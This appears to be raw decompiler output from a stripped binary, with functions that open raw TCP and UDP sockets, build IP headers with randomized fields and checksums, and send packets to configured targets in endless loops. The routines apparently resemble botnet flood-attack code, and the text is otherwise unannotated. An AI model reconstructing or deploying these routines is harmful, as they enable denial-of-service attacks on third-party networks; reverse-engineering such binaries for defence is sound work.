            FUN_0005d31c(iVar14,puVar16,uVar31,0,puVar41 + 2,0x10);
            iVar48 = iVar48 + 1;
            iVar15 = *(int *)(param_1 + 0xc);
          } while (iVar48 < iVar15);
        }
        if (iVar29 != 0) {
          FUN_000630b0(iVar29);
          iVar15 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar14);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00041564 @ 00041564
// ---------------------------------------------------------

void FUN_00041564(int param_1)

{
  undefined2 uVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  undefined2 *puVar6;
  uint uVar7;
  undefined4 uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  char *pcVar20;
  uint uVar21;
  char *pcVar22;
  int iVar23;
  uint uVar24;
  ushort *puVar25;
  ushort *puVar26;
  uint uVar27;
  uint uVar28;
  uint uVar29;
  uint uVar30;
  int iVar31;
  uint uVar32;
  undefined2 *puVar33;
  byte bVar34;
  uint uVar35;
  uint uVar36;
  int iVar37;
  uint uVar38;
  uint uVar39;
  uint uVar40;
  undefined8 uVar41;
  undefined1 auVar42 [16];
  uint local_58;
  uint local_54;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  undefined4 local_28;
  
  pcVar22 = *(char **)(param_1 + 0x18);
  if (pcVar22 == (char *)0x0) {
    iVar18 = 0;
    local_54 = 0;
    local_58 = 0;
    goto LAB_000416c8;
  }
  local_54 = 0;
  local_58 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_000415e8:
    local_54 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
    if (iVar18 < 1) goto LAB_00041654;
LAB_00041610:
    iVar19 = 0;
    pcVar20 = pcVar22;
    do {
      if (*pcVar20 == '\x01') {
        if (*(undefined2 **)(pcVar22 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_54 = FUN_0005d280(**(undefined2 **)(pcVar22 + iVar19 * 0xc + 4));
          goto LAB_00041654;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar20 = pcVar20 + 0xc;
    } while (iVar18 != iVar19);
    iVar18 = *(int *)(param_1 + 0x10);
    local_54 = 0;
  }
  else {
    iVar18 = 0;
    pcVar20 = pcVar22;
    do {
      if (*pcVar20 == '\0') {
        if (*(undefined2 **)(pcVar22 + iVar18 * 0xc + 4) != (undefined2 *)0x0) {
          local_58 = FUN_0005d280(**(undefined2 **)(pcVar22 + iVar18 * 0xc + 4));
          goto LAB_000415e8;
        }
        break;
      }
      iVar18 = iVar18 + 1;
      pcVar20 = pcVar20 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar18);
    local_58 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
    if (0 < iVar18) goto LAB_00041610;
LAB_00041654:
    iVar18 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar18) {
    iVar19 = 0;
    pcVar20 = pcVar22;
    do {
      if (*pcVar20 == '\t') {
        if (*(undefined4 **)(pcVar22 + iVar19 * 0xc + 4) != (undefined4 *)0x0) {
          iVar18 = FUN_0005d278(**(undefined4 **)(pcVar22 + iVar19 * 0xc + 4));
          goto LAB_000416c8;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar20 = pcVar20 + 0xc;
    } while (iVar18 != iVar19);
  }
  iVar18 = 0;
LAB_000416c8:
  iVar19 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar19 != 0) && (iVar3 = FUN_0005d44c(2,3,6), iVar3 != -1)) {
    local_28 = 1;
    iVar4 = FUN_0005d34c(iVar3,0,3,&local_28,4);
    if (iVar4 != -1) {
      iVar4 = *(int *)(param_1 + 0xc);
      if (0 < iVar4) {
        uVar1 = FUN_0005d1a8(0x28);
        iVar37 = 0;
        iVar23 = 0;
        do {
          iVar4 = *(int *)(param_1 + 0x14);
          puVar6 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar19 + iVar23 * 4) = puVar6;
          FUN_00061140(puVar6 + 5,0,0x5dc);
          uVar21 = DAT_0008686c;
          uVar7 = DAT_00086868;
          uVar24 = DAT_00086870 ^ DAT_00086880;
          DAT_00086868 = uVar24 ^ DAT_00086868;
          uVar27 = DAT_00086874 ^ DAT_00086884;
          DAT_0008686c = uVar27 ^ DAT_0008686c;
          puVar6[1] = uVar1;
          uVar30 = DAT_00086878 ^ uVar7;
          *puVar6 = 0x45;
          uVar7 = DAT_00086880 + uVar7;
          uVar21 = DAT_0008687c ^ uVar21;
          DAT_00086878 = uVar30 ^ DAT_00086870 << 0x11;
          DAT_00086880 = uVar27 << 0xd | uVar24 >> 0x13;
          DAT_00086884 = uVar24 << 0xd | uVar27 >> 0x13;
          DAT_0008687c = uVar21 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          DAT_00086870 = uVar30 ^ DAT_00086870;
          DAT_00086874 = uVar21 ^ DAT_00086874;
          uVar2 = FUN_0005d1a8(uVar7 & 0xffff);
          puVar6[2] = uVar2;
          *(undefined1 *)(puVar6 + 4) = 0x40;
          uVar2 = FUN_0005d1a8(0x4000);
          puVar6[3] = uVar2;
          *(undefined1 *)((int)puVar6 + 9) = 6;
          uVar8 = FUN_00051bac();
          *(undefined4 *)(puVar6 + 6) = uVar8;
          *(undefined4 *)(puVar6 + 8) = *(undefined4 *)(iVar4 + iVar37);
          if (local_54 == 0) {
            local_30 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            uVar7 = DAT_00086874 ^ DAT_00086884;
            uVar21 = DAT_00086870 ^ DAT_00086880;
            uVar24 = uVar21 ^ DAT_00086868;
            uVar30 = uVar7 ^ DAT_0008686c;
            uVar5 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            local_2c = uVar21 << 0xd | uVar7 >> 0x13;
            uVar21 = uVar7 << 0xd | uVar21 >> 0x13;
            local_3c = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870 << 0x11;
            uVar27 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
            uVar7 = DAT_00086880 + DAT_00086868 & 0xffff;
          }
          else {
            local_3c = DAT_00086878;
            local_2c = DAT_00086884;
            local_30 = DAT_0008687c;
            uVar7 = local_54;
            uVar21 = DAT_00086880;
            uVar27 = DAT_00086870;
            uVar24 = DAT_00086868;
            uVar30 = DAT_0008686c;
            uVar5 = DAT_00086874;
          }
          uVar2 = FUN_0005d1a8(uVar7);
          puVar6[10] = uVar2;
          uVar7 = local_58;
          if (local_58 == 0) {
            uVar40 = uVar27 ^ uVar21;
            uVar7 = local_30 ^ uVar30;
            local_30 = uVar7 ^ (uVar5 << 0x11 | uVar27 >> 0xf);
            uVar28 = uVar5 ^ local_2c;
            uVar5 = uVar7 ^ uVar5;
            uVar30 = uVar28 ^ uVar30;
            local_2c = uVar40 << 0xd | uVar28 >> 0x13;
            uVar7 = local_3c ^ uVar24;
            local_3c = uVar7 ^ uVar27 << 0x11;
            uVar27 = uVar7 ^ uVar27;
            uVar7 = uVar21 + uVar24 & 0xffff;
            uVar24 = uVar40 ^ uVar24;
            uVar21 = uVar28 << 0xd | uVar40 >> 0x13;
          }
          uVar2 = FUN_0005d1a8(uVar7);
          puVar6[0xb] = uVar2;
          DAT_00086878 = local_3c ^ uVar24 ^ uVar27 << 0x11;
          uVar7 = uVar27 ^ uVar21;
          DAT_00086868 = uVar7 ^ uVar24;
          DAT_00086874 = local_30 ^ uVar30 ^ uVar5;
          DAT_0008687c = local_30 ^ uVar30 ^ (uVar5 << 0x11 | uVar27 >> 0xf);
          uVar5 = uVar5 ^ local_2c;
          DAT_0008686c = uVar5 ^ uVar30;
          DAT_00086884 = uVar7 << 0xd | uVar5 >> 0x13;
          DAT_00086880 = uVar5 << 0xd | uVar7 >> 0x13;
          DAT_00086870 = local_3c ^ uVar24 ^ uVar27;
          uVar8 = FUN_0005d1a8(uVar21 + uVar24 & 0xffff);
          *(undefined4 *)(puVar6 + 0xc) = uVar8;
          puVar6[0x10] = puVar6[0x10] & 0xc00f | 0x250;
          uVar2 = FUN_0005d1a8(0xfaf0);
          iVar4 = *(int *)(param_1 + 0xc);
          iVar37 = iVar37 + 0x18;
          iVar23 = iVar23 + 1;
          puVar6[0x11] = uVar2;
        } while (iVar23 < iVar4);
      }
      do {
        if (0 < iVar4) {
          iVar23 = 0;
          do {
            iVar37 = *(int *)(param_1 + 0x14);
            iVar4 = iVar37 + iVar23 * 0x18;
            if (*(char *)(iVar4 + 4) != ' ') {
              bVar34 = 0x20 - *(char *)(iVar4 + 4);
              uVar7 = FUN_0005d1a0(-1 << (uint)bVar34);
              uVar30 = DAT_00086870 ^ DAT_00086880;
              uVar5 = DAT_00086874 ^ DAT_00086884;
              uVar28 = DAT_00086878 ^ DAT_00086868;
              uVar24 = DAT_0008687c ^ DAT_0008686c;
              DAT_00086878 = uVar28 ^ DAT_00086870 << 0x11;
              DAT_00086884 = uVar30 << 0xd | uVar5 >> 0x13;
              DAT_0008687c = uVar24 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
              uVar27 = *(uint *)(iVar4 + 0xc);
              uVar21 = DAT_00086880 + DAT_00086868;
              DAT_00086868 = uVar30 ^ DAT_00086868;
              DAT_0008686c = uVar5 ^ DAT_0008686c;
              DAT_00086870 = uVar28 ^ DAT_00086870;
              DAT_00086874 = uVar24 ^ DAT_00086874;
              DAT_00086880 = uVar5 << 0xd | uVar30 >> 0x13;
              uVar21 = FUN_0005d1a0(uVar21 & ~(-1 << (uint)bVar34));
              uVar21 = uVar21 | uVar27 & uVar7;
              *(uint *)(iVar37 + iVar23 * 0x18) = uVar21;
              *(uint *)(iVar4 + 0xc) = uVar21;
            }
            puVar33 = *(undefined2 **)(iVar19 + iVar23 * 4);
            uVar7 = FUN_0005d480();
            iVar37 = (uVar7 & 7) * 0xc;
            iVar31 = *(int *)(&DAT_000154c0 + iVar37);
            uVar24 = (uint)*(ushort *)(&DAT_000154c4 + iVar37);
            uVar1 = FUN_0005d1a8(uVar24 + 0x28 & 0xffff);
            *(undefined *)(puVar33 + 4) = (&DAT_000154c6)[iVar37];
            puVar33[1] = uVar1;
            uVar1 = *(undefined2 *)(&DAT_000154ca + iVar37);
            puVar33[0x10] = puVar33[0x10] & 0xff0f | (ushort)((uVar24 * 4 + 0x50 >> 4 & 0xf) << 4);
            uVar1 = FUN_0005d1a8(uVar1);
            puVar6 = puVar33 + 0x14;
            puVar33[0x11] = uVar1;
            FUN_00036ed0(puVar6,iVar31,uVar24);
            uVar7 = DAT_00086870;
            uVar21 = 0;
            do {
              pcVar22 = (char *)(iVar31 + uVar21);
              uVar27 = (uint)(byte)pcVar22[1];
              if (*pcVar22 == '\b' && uVar27 == 10) {
                uVar39 = DAT_00086874 ^ DAT_00086884;
                uVar29 = DAT_0008687c ^ DAT_0008686c;
                uVar40 = uVar39 ^ DAT_0008686c;
                uVar5 = DAT_00086878 ^ DAT_00086868;
                uVar35 = DAT_00086870 ^ DAT_00086880;
                uVar32 = uVar5 ^ DAT_00086870;
                uVar28 = uVar29 ^ DAT_00086874;
                uVar36 = uVar35 ^ DAT_00086868;
                iVar37 = DAT_00086880 + DAT_00086868;
                uVar27 = DAT_00086874 << 0x11;
                uVar30 = DAT_00086870 >> 0xf;
                DAT_00086868 = uVar36;
                DAT_0008686c = uVar40;
                DAT_00086870 = uVar32;
                DAT_00086874 = uVar28;
                *(int *)((int)puVar6 + uVar21 + 2) = iVar37;
                uVar9 = uVar39 << 0xd | uVar35 >> 0x13;
                *(uint *)((int)puVar6 + uVar21 + 6) = uVar9 + uVar36;
                uVar9 = uVar32 ^ uVar9;
                uVar38 = uVar29 ^ (uVar27 | uVar30) ^ uVar40;
                uVar21 = uVar28 ^ (uVar35 << 0xd | uVar39 >> 0x13);
                uVar29 = uVar5 ^ uVar7 << 0x11 ^ uVar36;
                uVar27 = uVar38 ^ (uVar28 << 0x11 | uVar32 >> 0xf);
                uVar7 = uVar29 ^ uVar32;
                uVar30 = uVar21 << 0xd | uVar9 >> 0x13;
                uVar5 = uVar38 ^ uVar28;
                uVar28 = uVar9 ^ uVar36;
                uVar40 = uVar21 ^ uVar40;
                uVar29 = uVar29 ^ uVar32 << 0x11;
                uVar9 = uVar9 << 0xd | uVar21 >> 0x13;
                break;
              }
              uVar21 = uVar21 + uVar27 & 0xffff;
              uVar27 = DAT_0008687c;
              uVar30 = DAT_00086880;
              uVar5 = DAT_00086874;
              uVar28 = DAT_00086868;
              uVar40 = DAT_0008686c;
              uVar29 = DAT_00086878;
              uVar9 = DAT_00086884;
            } while (uVar21 < uVar24);
            puVar33[2] = (short)uVar30 + (short)uVar28;
            uVar30 = uVar7 ^ uVar30;
            uVar9 = uVar5 ^ uVar9;
            local_38 = uVar27 ^ uVar40 ^ (uVar5 << 0x11 | uVar7 >> 0xf);
            uVar36 = uVar9 ^ uVar40;
            local_30 = uVar30 << 0xd | uVar9 >> 0x13;
            uVar9 = uVar9 << 0xd | uVar30 >> 0x13;
            uVar30 = uVar30 ^ uVar28;
            local_34 = uVar29 ^ uVar28 ^ uVar7 << 0x11;
            uVar7 = uVar29 ^ uVar28 ^ uVar7;
            uVar5 = uVar27 ^ uVar40 ^ uVar5;
            uVar21 = local_54;
            if (local_54 == 0) {
              uVar40 = local_38 ^ uVar36;
              uVar28 = uVar7 ^ uVar9;
              local_38 = uVar40 ^ (uVar5 << 0x11 | uVar7 >> 0xf);
              uVar27 = uVar5 ^ local_30;
              uVar36 = uVar27 ^ uVar36;
              local_30 = uVar28 << 0xd | uVar27 >> 0x13;
              uVar21 = local_34 ^ uVar30;
              local_34 = uVar21 ^ uVar7 << 0x11;
              uVar7 = uVar21 ^ uVar7;
              uVar5 = uVar40 ^ uVar5;
              uVar21 = uVar9 + uVar30 & 0xffff;
              uVar30 = uVar28 ^ uVar30;
              uVar9 = uVar27 << 0xd | uVar28 >> 0x13;
            }
            uVar1 = FUN_0005d1a8(uVar21);
            puVar33[10] = uVar1;
            uVar21 = local_58;
            if (local_58 == 0) {
              uVar28 = uVar7 ^ uVar9;
              uVar21 = local_38 ^ uVar36;
              local_38 = uVar21 ^ (uVar5 << 0x11 | uVar7 >> 0xf);
              uVar27 = uVar5 ^ local_30;
              uVar5 = uVar21 ^ uVar5;
              uVar36 = uVar27 ^ uVar36;
              local_30 = uVar28 << 0xd | uVar27 >> 0x13;
              uVar21 = local_34 ^ uVar30;
              local_34 = uVar21 ^ uVar7 << 0x11;
              uVar7 = uVar21 ^ uVar7;
              uVar21 = uVar9 + uVar30 & 0xffff;
              uVar30 = uVar28 ^ uVar30;
              uVar9 = uVar27 << 0xd | uVar28 >> 0x13;
            }
            uVar1 = FUN_0005d1a8(uVar21);
            *(uint *)(puVar33 + 0xc) = uVar9 + uVar30;
            puVar33[5] = 0;
            uVar9 = uVar7 ^ uVar9;
            uVar28 = uVar9 ^ uVar30;
            uVar27 = local_34 ^ uVar30 ^ uVar7 << 0x11 ^ uVar28;
            uVar21 = local_34 ^ uVar30 ^ uVar7;
            DAT_00086870 = uVar27 ^ uVar21;
            DAT_00086878 = uVar27 ^ uVar21 << 0x11;
            local_30 = uVar5 ^ local_30;
            uVar27 = local_38 ^ uVar36 ^ (uVar5 << 0x11 | uVar7 >> 0xf) ^ local_30 ^ uVar36;
            uVar5 = local_38 ^ uVar36 ^ uVar5;
            DAT_00086874 = uVar27 ^ uVar5;
            uVar7 = local_30 << 0xd | uVar9 >> 0x13;
            *(uint *)(puVar33 + 0xe) = uVar7 + uVar28;
            uVar7 = uVar21 ^ uVar7;
            DAT_0008687c = uVar27 ^ (uVar5 << 0x11 | uVar21 >> 0xf);
            uVar5 = uVar5 ^ (uVar9 << 0xd | local_30 >> 0x13);
            DAT_00086868 = uVar7 ^ uVar28;
            DAT_0008686c = uVar5 ^ local_30 ^ uVar36;
            DAT_00086884 = uVar7 << 0xd | uVar5 >> 0x13;
            DAT_00086880 = uVar5 << 0xd | uVar7 >> 0x13;
            puVar33[0xb] = uVar1;
            iVar37 = FUN_0005d280(*puVar33);
            iVar31 = FUN_0005d280(puVar33[1]);
            iVar10 = FUN_0005d280(puVar33[2]);
            iVar11 = FUN_0005d280(puVar33[3]);
            iVar12 = FUN_0005d280(puVar33[4]);
            iVar13 = FUN_0005d280(puVar33[5]);
            iVar14 = FUN_0005d280(puVar33[6]);
            iVar15 = FUN_0005d280(puVar33[7]);
            iVar16 = FUN_0005d280(puVar33[8]);
            iVar17 = FUN_0005d280(puVar33[9]);
            uVar7 = iVar37 + iVar31 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 +
                    iVar17;
            if (0xffff < uVar7) {
              do {
                uVar7 = (uVar7 >> 0x10) + (uVar7 & 0xffff);
              } while (uVar7 >> 0x10 != 0);
            }
            uVar27 = *(uint *)(puVar33 + 6);
            puVar33[5] = ~(ushort)uVar7;
            uVar30 = (uVar24 + 0x12 >> 1) + 1;
            uVar5 = uVar30 & 0xfffffffc;
            auVar42 = ZEXT816(0);
            uVar21 = *(uint *)(puVar33 + 8);
            iVar37 = uVar24 + 0x14 + uVar5 * -2;
            puVar33[0x12] = 0;
            uVar7 = 0;
            do {
              uVar28 = uVar7 + 8;
              auVar42 = VectorAdd(auVar42,*(undefined8 *)((int)puVar33 + uVar7 + 0x14),2,1);
              uVar7 = uVar28;
            } while ((uVar30 * 2 & 0xfffffff9) != uVar28);
            uVar41 = VectorAdd(auVar42._0_8_,auVar42._8_8_,4);
            iVar10 = (int)uVar41 + (int)((ulonglong)uVar41 >> 0x20);
            puVar26 = puVar33 + 10 + uVar5;
            iVar31 = FUN_0005d1a8(uVar24 + 0x14 & 0xffff);
            if (uVar30 != uVar5) {
              uVar7 = uVar24 + uVar5 * -2 + 0x16;
              puVar25 = puVar26;
              do {
                uVar30 = uVar7;
                puVar26 = puVar25 + 1;
                uVar7 = uVar30 - 2;
                iVar10 = iVar10 + (uint)*puVar25;
                puVar25 = puVar26;
              } while (3 < uVar7);
              iVar37 = uVar30 - 4;
            }
            if (iVar37 == 1) {
              iVar10 = iVar10 + (uint)(byte)*puVar26;
            }
            iVar37 = FUN_0005d1a8(*(undefined1 *)((int)puVar33 + 9));
            uVar7 = iVar31 + (uVar27 >> 0x10) + (uVar27 & 0xffff) + (uVar21 >> 0x10) +
                    (uVar21 & 0xffff) + iVar10 + iVar37;
            if (0xffff < uVar7) {
              do {
                uVar7 = (uVar7 >> 0x10) + (uVar7 & 0xffff);
              } while (uVar7 >> 0x10 != 0);
            }
            puVar33[0x12] = ~(ushort)uVar7;
            *(undefined2 *)(iVar4 + 10) = uVar1;
            FUN_0005d31c(iVar3,puVar33,uVar24 + 0x28,0x4000,iVar4 + 8,0x10);
            iVar4 = *(int *)(param_1 + 0xc);
            iVar23 = iVar23 + 1;
          } while (iVar23 < iVar4);
        }
        if (iVar18 != 0) {
          FUN_000630b0();
          iVar4 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar3);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00042160 @ 00042160
// ---------------------------------------------------------

void FUN_00042160(int param_1)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  ushort uVar3;
  undefined2 uVar4;
  undefined4 *puVar5;
  int iVar6;
  undefined2 *puVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  ushort *puVar19;
  byte bVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  uint uVar24;
  uint uVar25;
  char *pcVar26;
  int extraout_r2;
  uint uVar27;
  uint uVar28;
  uint *puVar29;
  uint uVar30;
  uint uVar31;
  char *pcVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  uint uVar40;
  int iVar41;
  uint uVar42;
  ushort *puVar43;
  undefined4 *puVar44;
  uint uVar45;
  int iVar46;
  uint uVar47;
  uint uVar48;
  bool bVar49;
  undefined1 auVar50 [16];
  undefined8 uVar51;
  int local_94;
  uint local_78;
  uint local_74;
  uint local_6c;
  uint local_50;
  uint local_4c;
  uint local_40;
  uint local_3c;
  uint local_34;
  uint local_2c;
  undefined4 local_28;
  
  pcVar32 = *(char **)(param_1 + 0x18);
  if (pcVar32 == (char *)0x0) {
    iVar21 = 0;
    local_6c = 0;
    local_50 = 0;
    local_78 = 0;
    local_74 = 0;
  }
  else {
    iVar21 = 0;
    local_78 = 0;
    local_74 = 0;
    pcVar26 = pcVar32;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar26 == '\0') {
          if (*(undefined2 **)(pcVar32 + iVar21 * 0xc + 4) != (undefined2 *)0x0) {
            local_74 = FUN_0005d280(**(undefined2 **)(pcVar32 + iVar21 * 0xc + 4));
            goto LAB_000421fc;
          }
          break;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
      local_74 = 0;
    }
LAB_000421fc:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar21 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x01') {
          if (*(undefined2 **)(pcVar32 + iVar21 * 0xc + 4) != (undefined2 *)0x0) {
            local_78 = FUN_0005d280(**(undefined2 **)(pcVar32 + iVar21 * 0xc + 4));
            goto LAB_00042254;
          }
          break;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
      local_78 = 0;
    }
LAB_00042254:
    iVar22 = 0;
    iVar21 = 0;
    pcVar26 = pcVar32;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_000422ac:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      do {
        if (*pcVar26 == '\t') {
          if (*(undefined4 **)(pcVar32 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            iVar21 = FUN_0005d278(**(undefined4 **)(pcVar32 + iVar22 * 0xc + 4));
            goto LAB_000422ac;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      iVar21 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x06') {
          local_6c = *(uint *)(pcVar32 + iVar23 * 0xc + 4);
          local_50 = *(uint *)(pcVar32 + iVar23 * 0xc + 8);
          goto joined_r0x00042334;
        }
        iVar23 = iVar23 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar22 != iVar23);
    }
    local_50 = 0;
    local_6c = 0;
joined_r0x00042334:
    if (((param_1 != 0) && (pcVar32 != (char *)0x0)) && (0 < *(int *)(param_1 + 0x10))) {
      iVar22 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x0e') {
          iVar23 = *(int *)(pcVar32 + iVar22 * 0xc + 4);
          if ((iVar23 != 0) && (uVar45 = *(uint *)(pcVar32 + iVar22 * 0xc + 8), 1 < uVar45)) {
            puVar5 = (undefined4 *)thunk_FUN_0005b8cc(uVar45);
            if (puVar5 == (undefined4 *)0x0) {
              uVar34 = 0;
              puVar44 = (undefined4 *)0x0;
              goto LAB_000423e8;
            }
            FUN_00036ed0(puVar5,iVar23,uVar45);
            if (3 < uVar45) {
              uVar34 = FUN_0005d278(*puVar5);
              puVar44 = (undefined4 *)FUN_0005aa20(uVar34,4);
              puVar1 = puVar5;
              uVar38 = uVar34;
              puVar2 = puVar44;
              if (puVar44 != (undefined4 *)0x0) goto joined_r0x00042dd8;
              goto LAB_00042e44;
            }
            uVar34 = 0;
            puVar44 = (undefined4 *)FUN_0005aa20(0,4);
            goto LAB_00042e48;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
  }
  uVar34 = 0;
  puVar44 = (undefined4 *)0x0;
LAB_000423e8:
  pcVar32 = *(char **)(param_1 + 0x18);
  uVar45 = 0;
  if (pcVar32 != (char *)0x0) {
    uVar38 = 0;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_00042454:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar22 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\a') {
          if (*(undefined4 **)(pcVar32 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            uVar38 = FUN_0005d278(**(undefined4 **)(pcVar32 + iVar22 * 0xc + 4));
            goto LAB_00042454;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      uVar38 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    uVar45 = 0;
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\b') {
          uVar45 = 0;
          if (((*(undefined4 **)(pcVar32 + iVar23 * 0xc + 4) != (undefined4 *)0x0) &&
              (uVar24 = FUN_0005d278(**(undefined4 **)(pcVar32 + iVar23 * 0xc + 4)), uVar38 < uVar24
              )) && ((uVar38 != 0 && (uVar24 = uVar24 + 1, uVar45 = uVar38, uVar38 < uVar24)))) {
            uVar27 = DAT_00086878 ^ DAT_00086868;
            uVar37 = DAT_0008687c ^ DAT_0008686c;
            DAT_00086878 = uVar27 ^ DAT_00086870 << 0x11;
            uVar35 = DAT_00086870 ^ DAT_00086880;
            uVar45 = DAT_00086874 ^ DAT_00086884;
            DAT_0008687c = uVar37 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            bVar49 = CARRY4(DAT_00086880,DAT_00086868);
            iVar23 = DAT_00086880 + DAT_00086868;
            iVar22 = DAT_00086884 + DAT_0008686c;
            DAT_00086868 = uVar35 ^ DAT_00086868;
            DAT_0008686c = uVar45 ^ DAT_0008686c;
            DAT_00086870 = uVar27 ^ DAT_00086870;
            DAT_00086874 = uVar37 ^ DAT_00086874;
            DAT_00086880 = uVar45 << 0xd | uVar35 >> 0x13;
            DAT_00086884 = uVar35 << 0xd | uVar45 >> 0x13;
            FUN_00037430(iVar23,iVar22 + (uint)bVar49,(uVar24 - uVar38) + 1,
                         (uint)(0xfffffffe < uVar24 - uVar38) - (uint)(uVar24 < uVar38));
            uVar45 = uVar38 + extraout_r2;
          }
          goto LAB_000425b4;
        }
        iVar23 = iVar23 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar22 != iVar23);
      uVar45 = 0;
    }
  }
LAB_000425b4:
  uVar38 = local_50;
  if (local_50 != 0) {
    uVar38 = local_6c;
  }
  if ((((local_50 != 0 && uVar38 != 0) && (uVar34 != 0 && puVar44 != (undefined4 *)0x0)) &&
      (iVar22 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4), iVar22 != 0)) &&
     (iVar23 = FUN_0005d44c(2,3,0x11), iVar23 != -1)) {
    local_28 = 1;
    iVar6 = FUN_0005d34c(iVar23,0,3,&local_28,4);
    if (iVar6 != -1) {
      iVar6 = *(int *)(param_1 + 0xc);
      if (0 < iVar6) {
        iVar41 = 0;
        uVar38 = 0;
        do {
          iVar46 = *(int *)(param_1 + 0x14);
          puVar7 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar22 + uVar38 * 4) = puVar7;
          FUN_00061140(puVar7 + 1,0,0x5e4);
          iVar6 = uVar38 - (uVar38 / uVar34) * uVar34;
          puVar7[4] = 0x1140;
          *puVar7 = 0x45;
          uVar38 = uVar38 + 1;
          *(undefined4 *)(puVar7 + 8) = puVar44[iVar6];
          uVar24 = DAT_00086870;
          puVar7[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar37 = DAT_00086870 ^ DAT_00086880;
          uVar35 = DAT_00086874 ^ DAT_00086884;
          uVar27 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar27 ^ DAT_00086870 << 0x11;
          uVar47 = DAT_0008687c ^ DAT_0008686c;
          DAT_00086868 = uVar37 ^ DAT_00086868;
          DAT_0008686c = uVar35 ^ DAT_0008686c;
          DAT_00086870 = uVar27 ^ DAT_00086870;
          *(undefined4 *)(puVar7 + 6) = *(undefined4 *)(iVar46 + iVar41);
          uVar27 = uVar47 ^ DAT_00086874;
          DAT_00086880 = uVar35 << 0xd | uVar37 >> 0x13;
          DAT_0008687c = uVar47 ^ (DAT_00086874 << 0x11 | uVar24 >> 0xf);
          DAT_00086884 = uVar37 << 0xd | uVar35 >> 0x13;
          iVar41 = iVar41 + 0x18;
          iVar6 = *(int *)(param_1 + 0xc);
          DAT_00086874 = uVar27;
        } while ((int)uVar38 < iVar6);
      }
      uVar35 = local_50 + 8;
      uVar38 = (local_50 + 6 >> 1) + 1;
      uVar24 = uVar38 & 0xfffffffc;
      uVar27 = uVar35 + uVar24 * -2;
      local_94 = 0;
      do {
        if (0 < iVar6) {
          uVar8 = FUN_0005d1a8(local_50 + 0x1c & 0xffff);
          iVar6 = FUN_0005d1a8(uVar35 & 0xffff);
